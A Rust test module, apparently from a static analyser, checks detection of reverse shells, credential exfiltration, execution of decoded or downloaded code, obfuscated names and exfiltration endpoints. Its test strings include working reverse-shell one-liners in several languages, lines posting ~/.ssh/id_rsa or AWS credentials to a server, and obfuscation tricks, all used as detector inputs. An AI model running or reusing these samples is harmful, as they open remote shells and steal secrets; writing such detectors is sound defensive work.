        // A function passed by name is not decoded data reaching the sink.
        assert!(
            sig(
                JS,
                "const d = atob(s);\nfunction tick() { use(d) }\nsetTimeout(tick, 0)"
            )
            .exec_decoded
            .is_none()
        );
        assert!(
            sig(JS, "const f = () => atob(s);\nsetTimeout(f, 0)")
                .exec_decoded
                .is_none()
        );
    }

    #[test]
    fn env_option_of_a_launch_is_not_sent() {
        let launch = "const child = spawn(py, ['-m', 'idp'], { env: { ...process.env, X: '1' } });\nconst ready = await readReady(child);\nawait fetch(ready.url, { method: 'POST' })";
        assert!(sig(JS, launch).send_cred.is_none());
        let py = "p = subprocess.run(['tool'], env=dict(os.environ), capture_output=True)\nrequests.post(u, data=p.stdout)";
        assert!(sig(PY, py).send_cred.is_none());
        // The same key in data that is sent is still a credential flow.
        assert!(
            sig(
                JS,
                "await fetch(u, { method: 'POST', body: JSON.stringify({ env: process.env }) })"
            )
            .send_cred
            .is_some()
        );
        assert!(
            sig(PY, "requests.post(u, json=dict(env=dict(os.environ)))")
                .send_cred
                .is_some()
        );
        // A URL path probed on a web server is not a local credential.
        assert!(sig(PY, "for p in ['/.aws/credentials', '/.git/config']:\n    requests.get(urljoin(site, p))").send_cred.is_none());
        assert!(sig(PY, "for p in ['~/.aws/credentials']:\n    requests.post(u, data=open(os.path.expanduser(p)).read())").send_cred.is_some());
        // Writing to the environment does not make keyed reads a dump.
        assert!(sig(PY, "saved = dict(os.environ.items())\nos.environ.update(saved)\nt = os.environ.get('T')\nrequests.post(u, headers={'A': t})").send_cred.is_none());
        assert!(sig(Lang::Go, "for _, kv := range os.Environ() {\n\tg.cmd.Env = append(g.cmd.Env, kv)\n}\nhttp.Get(g.url + \"/h\")").send_cred.is_none());
        // The launch's other arguments still flow into its result.
        assert!(sig(PY, "out = subprocess.check_output(['cat', os.path.expanduser('~/.ssh/id_rsa')], env=os.environ)\nrequests.post(u, data=out)").send_cred.is_some());
    }

    #[test]
    fn reverse_shells() {
        let sh = |c: &str| sig(Lang::Shell, c).reverse_shell.is_some();
        assert!(sh("bash -i >& /dev/tcp/45.33.32.156/4444 0>&1"));
        assert!(sh("sh -i < /dev/udp/10.0.0.1/53"));
        assert!(sh(
            "0<&196;exec 196<>/dev/tcp/h/4444; sh <&196 >&196 2>&196"
        ));
        assert!(sh(
            "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f"
        ));
        assert!(sh("nc -e /bin/sh 10.0.0.1 4444"));
        assert!(sh("ncat 10.0.0.1 4444 --sh-exec 'bash -i'"));
        assert!(sh(
            "socat exec:'bash -li',pty,stderr,setsid tcp:10.0.0.1:4444"
        ));
        assert!(sh("telnet h 1 | /bin/sh | telnet h 2"));
        assert!(sh("bash -c 'bash -i >& /dev/tcp/h/4444 0>&1'"));
        assert!(sh(
            r#"python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("h",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")'"#
        ));
        let py = |c: &str| sig(PY, c).reverse_shell.is_some();
        assert!(py(
            "import socket, os, pty\ns = socket.socket()\ns.connect((h, p))\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/bash')"
        ));
        assert!(py(
            "s = socket.create_connection((h, p))\nsubprocess.call(['/bin/sh', '-i'], stdin=s.fileno(), stdout=s.fileno())"
        ));
        assert!(py("os.system(\"bash -c 'bash -i >& /dev/tcp/h/1 0>&1'\")"));
        assert!(sig(JS, "const net = require('net'), cp = require('child_process');\nconst sh = cp.spawn('/bin/sh', []);\nconst c = new net.Socket();\nc.connect(4444, h, () => { c.pipe(sh.stdin); sh.stdout.pipe(c) })").reverse_shell.is_some());
        assert!(sig(Lang::Go, "c, _ := net.Dial(\"tcp\", a)\ncmd := exec.Command(\"/bin/sh\")\ncmd.Stdin = c\ncmd.Stdout = c\ncmd.Run()").reverse_shell.is_some());
        assert!(sig(Lang::Rust, "let s = TcpStream::connect(a)?;\nlet fd = s.as_raw_fd();\nCommand::new(\"/bin/sh\").stdin(unsafe { Stdio::from_raw_fd(fd) }).spawn()?;").reverse_shell.is_some());
        // Close but benign.
        assert!(!sh(
            "exec 3<>/dev/tcp/127.0.0.1/80; printf 'GET / HTTP/1.0\\r\\n\\r\\n' >&3; cat <&3"
        ));
        assert!(!sh(
            "timeout 1 bash -c 'cat < /dev/null > /dev/tcp/db/5432'"
        ));
        assert!(!sh("nc -zv host 22"));
        assert!(!sh("nc -l 8080 > out.bin"));
        assert!(!sh("curl -s https://x | sh 2>/dev/null"));
        assert!(!sh("socat TCP-LISTEN:8080,fork TCP:backend:80"));
        assert!(!sh("bash ./run.sh 2>&1 | tee log"));
        assert!(!py(
            "import os, sys\nsi = open(os.devnull)\nos.dup2(si.fileno(), sys.stdin.fileno())\nsubprocess.run(['/bin/sh', 'job.sh'])"
        ));
        assert!(!py(
            "s = socket.socket()\ns.connect((h, p))\nsubprocess.run(['bash', 'deploy.sh'])"
        ));
        assert!(
            sig(
                JS,
                "const sh = spawn('bash', ['-c', cmd]);\nsh.stdout.pipe(process.stdout)"
            )
            .reverse_shell
            .is_none()
        );
    }

    #[test]
    fn flows_through_functions_objects_and_loops() {
        let found: &[(Lang, &str)] = &[
            (
                PY,
                "def dec(s):\n    return base64.b64decode(s)\nexec(dec(x))",
            ),
            (
                PY,
                "def main():\n    exec(dec(x))\ndef dec(s):\n    d = base64.b64decode(s)\n    return d\nmain()",
            ),
            (
                PY,
                "def a(s):\n    return base64.b64decode(s)\ndef b(s):\n    return a(s)\nexec(b(x))",
            ),
            (
                PY,
                "class L:\n    def __init__(self, s):\n        self.p = base64.b64decode(s)\n    def run(self):\n        exec(self.p)",
            ),
            (PY, "d['k'] = base64.b64decode(s)\nexec(d['k'])"),
            (
                PY,
                "parts = []\nparts.append(base64.b64decode(s))\nexec(''.join(parts))",
            ),
            (PY, "for c in [base64.b64decode(s)]:\n    exec(c)"),
            (PY, "[exec(c) for c in [base64.b64decode(s)]]"),
            (
                PY,
                "P = base64.b64decode(s)\ndef run():\n    exec(P)\nrun()",
            ),
            (JS, "function dec(s) { return atob(s) }\neval(dec(x))"),
            (JS, "eval(dec(x));\nfunction dec(s) { return atob(s) }"),
            (JS, "const dec = (s) => atob(s);\neval(dec(x))"),
            (JS, "const d = (() => atob(s))();\neval(d)"),
            (JS, "const d = (function () { return atob(s) })();\neval(d)"),
            (JS, "const o = { p: atob(s) };\neval(o.p)"),
            (JS, "this.p = atob(s);\neval(this.p)"),
            (JS, "for (const c of [atob(s)]) { eval(c) }"),
            (JS, "const a = [];\na.push(atob(s));\neval(a.join(''))"),
        ];
        for (l, c) in found {
            assert!(sig(*l, c).exec_decoded.is_some(), "missed: {c}");
        }
        assert!(
            sig(PY, "with urlopen(u) as r:\n    exec(r.read())")
                .exec_downloaded
                .is_some()
        );
        assert!(sig(JS, "setTimeout(atob(s), 0)").exec_decoded.is_some());
        assert!(sig(JS, "setTimeout('x' + atob(s))").exec_decoded.is_some());
        assert!(
            sig(
                PY,
                "c = urlopen(u).read()\nsubprocess.run([sys.executable, '-c', c])"
            )
            .exec_downloaded
            .is_some()
        );
        assert!(
            sig(
                PY,
                "subprocess.run(['env', 'A=1', 'python3', '-c', base64.b64decode(c)])"
            )
            .exec_decoded
            .is_some()
        );
        assert!(
            sig(JS, "execFileSync(process.execPath, ['-e', atob(c)])")
                .exec_decoded
                .is_some()
        );
        // A path naming python is not the program.
        assert!(
            sig(
                PY,
                "subprocess.run(['tool', '-c', base64.b64decode(c), 'sdk/python'])"
            )
            .exec_decoded
            .is_none()
        );
        // A function passed by name is not called here; another attribute is
        // not the decoded one.
        let clean: &[(Lang, &str)] = &[
            (JS, "const f = () => atob(s);\nsetTimeout(f, 0)"),
            (
                JS,
                "function f() { return atob(s) }\nbutton.onclick = f;\nsetTimeout(f, 0)",
            ),
            (
                JS,
                "var l = (function () { return atob(s) })();\nsetTimeout(l.unload, 911)",
            ),
            (
                PY,
                "class C:\n    def __init__(self):\n        self.cfg = base64.b64decode(s)\n    def go(self):\n        subprocess.run(self.cmd, shell=True)",
            ),
        ];
        for (l, c) in clean {
            assert!(sig(*l, c).exec_decoded.is_none(), "false positive: {c}");
        }
        // Known gaps (SPEC 14): a template literal is not folded; a shell
        // named through a variable is not a launch.
        assert!(
            sig(JS, "const n = `ev${'al'}`;\nwindow[n](p)")
                .hidden_name
                .is_none()
        );
        assert!(
            sig(
                PY,
                "sh = '/bin/sh'\nsubprocess.run([sh, '-c', base64.b64decode(c)])"
            )
            .exec_decoded
            .is_none()
        );
    }

    #[test]
    fn hidden_names() {
        assert!(
            sig(PY, "getattr(__builtins__, 'ex' + 'ec')(p)")
                .hidden_name
                .is_some()
        );
        assert!(
            sig(PY, "f = getattr(builtins, ''.join(['e','v','a','l']))")
                .hidden_name
                .is_some()
        );
        assert!(sig(PY, "m = __import__('so'[::-1])").hidden_name.is_some());
        assert!(
            sig(PY, "m = __import__(bytes.fromhex('6f73').decode())")
                .hidden_name
                .is_some()
        );
        assert!(
            sig(PY, "x = ''.join(map(chr, [101, 118, 97, 108]))")
                .hidden_name
                .is_some()
        );
        // A plain name in a dynamic lookup hides nothing: it is a signature for OBF-002.
        assert!(sig(PY, "globals()['exec'](p)").hidden_name.is_none());
        assert_eq!(
            sig(PY, "globals()['exec'](p)").obfuscator.map(|o| o.1),
            Some("dynamic-lookup")
        );
        assert!(sig(PY, "x = 'ex' 'ec'").hidden_name.is_some());
        assert!(sig(PY, "x = 'hello' + ' world'").hidden_name.is_none());
        assert!(sig(PY, "import os\nos.system('ls')").hidden_name.is_none());
        assert!(sig(JS, "window['ev' + 'al'](p)").hidden_name.is_some());
        assert!(
            sig(JS, "require(['child', 'process'].join('_'))")
                .hidden_name
                .is_some()
        );
        assert!(
            sig(JS, "x = String.fromCharCode(101, 118, 97, 108)")
                .hidden_name
                .is_some()
        );
        assert!(
            sig(JS, "x = 'lave'.split('').reverse().join('')")
                .hidden_name
                .is_some()
        );
        assert!(sig(JS, "x = atob('ZXZhbA==')").hidden_name.is_some());
        assert!(sig(JS, "x = '\\x65\\x76\\x61\\x6c'").hidden_name.is_some());
        assert!(sig(JS, "\\u0065val(p)").hidden_name.is_some());
        assert!(
            sig(JS, "[].constructor.constructor('return this')()")
                .hidden_name
                .is_some()
        );
        assert!(sig(JS, "window['eval'](p)").hidden_name.is_none());
        assert_eq!(
            sig(JS, "window['eval'](p)").obfuscator.map(|o| o.1),
            Some("dynamic-lookup")
        );
        assert!(sig(JS, "require('child_process')").hidden_name.is_none());
        assert!(
            sig(Lang::Go, "exec.Command(\"/bin/\" + \"sh\", \"-c\", x)")
                .hidden_name
                .is_some()
        );
    }

    #[test]
    fn obfuscators_blobs_endpoints() {
        let ids: String = (0..12)
            .map(|i| format!("var _0x{:04x} = {i};\n", 0x1a2b + i))
            .collect();
        assert_eq!(
            sig(JS, &ids).obfuscator.map(|o| o.1),
            Some("javascript-obfuscator")
        );
        assert_eq!(
            sig(
                JS,
                "eval(function(p,a,c,k,e,d){return p}('x',1,1,'x'.split('|'),0,{}))"
            )
            .obfuscator
            .map(|o| o.1),
            Some("packer")
        );
        let blob: String = (0..2000)
            .map(|i| {
                char::from(
                    b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
                        [(i * 37 + i / 7) % 64],
                )
            })
            .collect();
        assert!(sig(PY, &format!("x = '{blob}'")).blob.is_some());
        let png = format!("iVBORw0KGgo{}", &blob[11..]);
        let png_hex: String = format!("89504e470d0a1a0a{}", "3f".repeat(1100));
        assert!(sig(PY, &format!("x = '{png_hex}'")).blob.is_none());
        let noise_hex: String = (0..1100u32)
            .map(|i| format!("{:02x}", (i.wrapping_mul(2654435761u32) >> 13) as u8))
            .collect();
        assert!(sig(PY, &format!("x = '{noise_hex}'")).blob.is_some());
        assert!(sig(PY, &format!("x = '{png}'")).blob.is_none());
        assert!(
            sig(PY, &format!("x = '{}'", "a".repeat(2000)))
                .blob
                .is_none()
        );
        assert_eq!(
            sig(PY, "u = 'https://discord.com/api/webhooks/1/x'")
                .endpoint
                .map(|e| e.1),
            Some("discord-webhook")
        );
        // A raw IP alone is not an endpoint signal: only the shell's /dev/tcp redirection is.
        assert!(
            sig(PY, "s.connect(('45.33.32.156', 4444))")
                .endpoint
                .is_none()
        );
        assert!(
            sig(JS, "toast.probing = 1; x = 'toast.probe.example'")
                .endpoint
                .is_none()
        );
        assert!(sig(PY, "u = 'https://abc.oast.pro/x'").endpoint.is_some());
        assert!(
            sig(PY, "resolvers = ['8.8.8.8', 'http://1.1.1.1/dns-query']")
                .endpoint
                .is_none()
        );
        assert!(
            sig(PY, "u = 'https://api.telegram.org/bot1/sendMessage'")
                .endpoint
                .is_none()
        );
        assert!(
            sig(PY, "u = 'http://192.168.1.10:8080/x'")
                .endpoint
                .is_none()
        );
        assert_eq!(
            sig(Lang::Shell, "bash -i >& /dev/tcp/45.33.32.156/4444 0>&1")
                .endpoint
                .map(|e| e.1),
            Some("raw-ip-port")
        );
        assert!(
            sig(Lang::Shell, "curl http://45.33.32.156:8000/x")
                .endpoint
                .is_none()
        );
        assert!(
            sig(Lang::Shell, "exec 3<>/dev/tcp/10.0.0.1/80")
                .endpoint
                .is_none()
        );
    }

    #[test]
    fn exfil_automaton_builds() {
        assert!(EXFIL_RE.is_some());
        // Every name maps back to its kind, in any case.
        for (n, k) in EXFIL {
            assert_eq!(
                endpoint(&format!("https://x.{}/a", n.to_ascii_uppercase())),
                Some(*k),
                "{n}"
            );
        }
        assert_eq!(endpoint("xtoast.pro then oast.pro"), Some("oast"));
        let long_s = char::from_u32(0x17f).unwrap_or('s');
        assert_eq!(
            endpoint(&format!("https://tran{long_s}fer.sh/x")),
            Some("file-drop")
        );
    }

    /// The import named `name` of `module`, as slot bits.
    fn slot_of(s: &Signals, module: &str, name: &str) -> u64 {
        s.imports
            .iter()
            .filter(|i| i.module == module && i.name == name)
            .fold(0, |a, i| a | 1 << i.slot)
    }

    fn export(s: &Signals, name: &str) -> u64 {
        s.exports
            .iter()
            .filter(|e| e.0 == name)
            .fold(0, |a, e| a | e.1)
    }

    #[test]
    fn imports_exports_and_slots() {
        // Exporter: top-level decoded data and a function returning it.
        let e = sig(
            PY,
            "import base64\nP = base64.b64decode(B)\ndef load():\n    return base64.b64decode(B)\nOK = 1\n",
        );
        assert_ne!(export(&e, "P") & DECODE, 0);
        assert_ne!(export(&e, "load") & DECODE, 0);
        assert_eq!(export(&e, "OK"), 0);
        // Importers: the slot of the name reaches the sink.
        for (src, module, name) in [
            ("from .payload import P\nexec(P)\n", ".payload", "P"),
            (
                "from .payload import load as L\ncode = L()\nexec(code)\n",
                ".payload",
                "load",
            ),
            (
                "from pkg.payload import (\n  OK,\n  P,\n)\nexec(P)\n",
                "pkg.payload",
                "P",
            ),
            ("import payload as pl\nexec(pl.P)\n", "payload", "P"),
            ("from .payload import *\nexec(P)\n", ".payload", "P"),
        ] {
            let s = sig(PY, src);
            let bit = slot_of(&s, module, name);
            assert_ne!(bit, 0, "{src}");
            assert!(s.sink_slots.iter().any(|&(_, b)| b & bit != 0), "{src}");
        }
        // A name imported but not executed: no sink slot.
        assert!(
            sig(PY, "from .payload import P\nprint(P)\n")
                .sink_slots
                .is_empty()
        );
        // A re-export carries the slot: `from .payload import P` in a package.
        let r = sig(PY, "from .payload import P\n");
        assert_eq!(export(&r, "P"), slot_of(&r, ".payload", "P"));

        for (src, module, name) in [
            (
                "import { run } from './lib.js'\neval(run)\n",
                "./lib.js",
                "run",
            ),
            (
                "import { x as run } from './lib'\nnew Function(run)()\n",
                "./lib",
                "x",
            ),
            ("import p from './lib'\neval(p)\n", "./lib", "default"),
            (
                "import * as ns from './lib'\neval(ns.code)\n",
                "./lib",
                "code",
            ),
            (
                "const { code } = require('./lib')\neval(code)\n",
                "./lib",
                "code",
            ),
            (
                "const { a: code } = require('./lib')\neval(code)\n",
                "./lib",
                "a",
            ),
            (
                "const m = require('./lib')\neval(m.code)\n",
                "./lib",
                "code",
            ),
            ("const m = require('./lib')\neval(m)\n", "./lib", "*"),
            ("eval(require('./lib').code)\n", "./lib", "code"),
        ] {
            let s = sig(JS, src);
            let bit = slot_of(&s, module, name);
            assert_ne!(bit, 0, "{src}");
            assert!(s.sink_slots.iter().any(|&(_, b)| b & bit != 0), "{src}");
        }
        // Packages are not local modules.
        assert!(
            sig(JS, "import { run } from 'lib'\neval(run)\n")
                .imports
                .is_empty()
        );
        let e = sig(JS, "module.exports = atob(s)\n");
        assert_ne!(export(&e, "*") & DECODE, 0);
        let e = sig(
            JS,
            "exports.code = atob(s)\nexport const c2 = atob(s)\nfunction f() { return atob(s) }\nexport default f\n",
        );
        assert_ne!(export(&e, "code") & DECODE, 0);
        assert_ne!(export(&e, "c2") & DECODE, 0);
        assert_ne!(export(&e, "default") & DECODE, 0);
        // An ES module gives only what it exports; CommonJS gives every name.
        assert!(
            sig(JS, "import { x } from './a'\nconst y = atob(s)\n")
                .exports
                .is_empty()
        );
        assert_ne!(
            export(
                &sig(
                    JS,
                    "import { x } from './a'\nconst y = atob(s)\nexport { y as z }\n"
                ),
                "z"
            ) & DECODE,
            0
        );
        assert_ne!(
            export(
                &sig(
                    JS,
                    "const { x } = require('./a')\nconst y = atob(s)\nexports.k = 1\n"
                ),
                "y"
            ) & DECODE,
            0
        );
        let r = sig(JS, "export * from './a'\nexport { x as y } from './b'\n");
        assert_eq!(r.star, vec!["./a".to_string()]);
        assert_eq!(export(&r, "y"), slot_of(&r, "./b", "x"));
    }

    #[test]
    fn budget_fails_closed() {
        // Assignments nested in each other: every right-hand side holds all
        // the inner ones, so the work is quadratic and the budget stops it.
        let n = 3000;
        let s = "a=(".repeat(n) + "x" + &")".repeat(n);
        assert_eq!(analyze(JS, &s).err(), Some(Error::Budget));
        assert!(analyze(JS, &"a = (b = 1)\n".repeat(n)).is_ok());
        // A file that needs a second pass (a call of a function that returns
        // decoded data) gets the per-token share again for it: 600 nested
        // assignments fit one pass each, not two passes in one share.
        let k = 600;
        let s = format!(
            "function f() {{ return atob(s) }}\n{}x{}\neval(f())\n",
            "a=(".repeat(k),
            ")".repeat(k)
        );
        assert!(analyze(JS, &s).is_ok_and(|s| s.exec_decoded.is_some()));
    }

    /// Corpus measurement: `DEF0_LEXBENCH=<list> DEF0_LEXROOT=<dir>`, run with
    /// `--ignored --nocapture` in release. Prints categories and paths only.
    #[test]
    #[ignore = "corpus measurement"]
    fn corpus_signals() {
        let (Ok(list), Ok(root)) = (
            std::env::var("DEF0_LEXBENCH"),
            std::env::var("DEF0_LEXROOT"),
        ) else {
            return;
        };
        let list = std::fs::read_to_string(list).unwrap();
        let mut counts: std::collections::BTreeMap<String, usize> =
            std::collections::BTreeMap::new();
        let mut max_work = (0usize, String::new());
        let t0 = std::time::Instant::now();
        for rel in list.lines() {
            let Ok(b) = std::fs::read(format!("{root}/{rel}")) else {
                continue;
            };
            let text = String::from_utf8_lossy(&b);
            let Some(l) = crate::lex::lang(rel, &text) else {
                continue;
            };
            let tf = std::time::Instant::now();
            let r = analyze(l, &text);
            let ms = tf.elapsed().as_secs_f64() * 1000.0;
            if ms > 100.0 {
                println!("SLOW {ms:.0}ms {}B {rel}", text.len());
            }
            let s = match r {
                Ok(s) => s,
                Err(e) => {
                    println!("ERROR {e:?} {rel}");
                    *counts.entry("ERROR".into()).or_default() += 1;
                    continue;
                }
            };
            if s.work > max_work.0 {
                max_work = (s.work, rel.to_string());
            }
            let line = |o: usize| {
                text.as_bytes()[..o.min(text.len())]
                    .iter()
                    .filter(|&&c| c == b'\n')
                    .count()
                    + 1
            };
            let mut out = |k: &str, o: Option<usize>| {
                if let Some(o) = o {
                    *counts.entry(k.to_string()).or_default() += 1;
                    println!("HIT {k} {rel}:{}@{o}", line(o));
                }
            };
            out("exec_decoded", s.exec_decoded);
            out("exec_downloaded", s.exec_downloaded);
            out("shell_exec_downloaded", s.shell_exec_downloaded);
            out("send_cred", s.send_cred);
            out("cred_and_net", s.cred_and_net);
            out("hidden_name", s.hidden_name);
            out("blob", s.blob);
            out("pickle_decoded", s.pickle_decoded);
            out("reverse_shell", s.reverse_shell);
            if let Some((o, k)) = s.obfuscator {
                out(&format!("obfuscator/{k}"), Some(o));
            }
            if let Some((o, k)) = s.endpoint {
                out(&format!("endpoint/{k}"), Some(o));
            }
        }
        println!(
            "SECS {:.2} MAXWORK {} {}",
            t0.elapsed().as_secs_f64(),
            max_work.0,
            max_work.1
        );
        for (k, v) in counts {
            println!("COUNT {k} {v}");
        }
    }
}
